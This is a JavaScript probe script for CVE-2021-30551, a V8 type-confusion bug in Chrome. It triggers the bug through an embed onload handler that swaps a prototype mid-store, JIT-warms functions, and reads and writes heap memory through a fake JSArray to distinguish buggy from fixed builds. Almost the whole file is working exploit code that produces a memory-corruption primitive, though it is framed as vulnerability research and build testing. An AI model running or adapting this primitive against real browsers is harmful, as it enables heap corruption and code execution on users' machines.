// CVE-2021-30551 probe2: settle the (a) no-fake-read vs (c) fake-read-but-
// short-length ambiguity from t30551probe.js.
//
// P5: .length discriminator. In a BUGGY build the inner store's descriptor
//     keeps field_map = Class(array map), so TurboFan types the load as a
//     JSArray and `object.corrupted_prop.length` reads *(HeapNumber+12) --
//     whatever follows the HeapNumber in the heap -> DEFINED (object or Smi).
//     In a FIXED build the field is generalized to Any -> number.length ->
//     UNDEFINED. Warm getLen on o2's own map (no deopt confounder).
// P6: write-then-read self-probe re-check (region known mapped from probe1).
(function () {
  var rep = function (k, v) { try { report(k, v); } catch (e) {} };
  var out = {};
  try {
    var V2 = 5.8636505369363415e-270;
    var array = [1.1];
    array.prop = 1;
    global_object = {};
    var embedsFired = 0;

    function setPropertyViaEmbed(object, value, handler) {
      var embed = document.createElement('embed');
      embed.onload = handler;
      embed.type = 'text/html';
      Object.setPrototypeOf(global_object, embed);
      document.body.appendChild(embed);
      object.corrupted_prop = value;
      embed.remove();
    }

    var o1 = { __proto__: global_object };
    o1.regular_prop = 1;
    setPropertyViaEmbed(o1, V2, function () {
      embedsFired++;
      Object.setPrototypeOf(global_object, null);
      o1.corrupted_prop = array;
    });
    var o2 = { __proto__: global_object };
    o2.regular_prop = 1;
    setPropertyViaEmbed(o2, V2, function () {
      embedsFired++;
      Object.setPrototypeOf(global_object, null);
      o2.corrupted_prop = array;
      o1.regular_prop = 1.1; // deprecate o1's map (gist exact)
    });

    out.embedsFired = embedsFired;
    out.P0_endstate = [typeof o1.corrupted_prop, typeof o2.corrupted_prop];

    // --- P5: .length discriminator ---
    function getLen(object) { return object.corrupted_prop.length; }
    out.P5_first = getLen(o2); // interpreted: undefined expected either way
    for (var i = 0; i < 100000; ++i) getLen(o2);
    out.P5_len_o2 = getLen(o2);
    out.P5_len_o1 = getLen(o1);
    out.P5_val = [String(out.P5_len_o2), String(out.P5_len_o1)];
    out.P5_verdict = (out.P5_len_o2 !== undefined || out.P5_len_o1 !== undefined)
      ? 'FIRES (buggy build: field_map=Class(array), JIT sees fake JSArray)'
      : 'CLEAN (fixed build: field generalized, number.length=undefined)';

    // --- P6: write-then-read self-probe re-check ---
    function jit(object, idx, value) {
      if (value) object.corrupted_prop[idx] = value;
      return object.corrupted_prop[idx];
    }
    for (var i = 0; i < 100000; ++i) jit(o2, 0, 1.1);
    jit(o2, 5, 77.7);
    out.P6_probe = jit(o2, 5, 0);
    out.P6_region = [];
    for (var i = 0; i < 8; ++i) out.P6_region.push(jit(o2, i, 0));

    rep('PROBE2', JSON.stringify(out));
  } catch (e) {
    rep('PROBE2_ERR', String((e && e.stack) || e));
  }
})();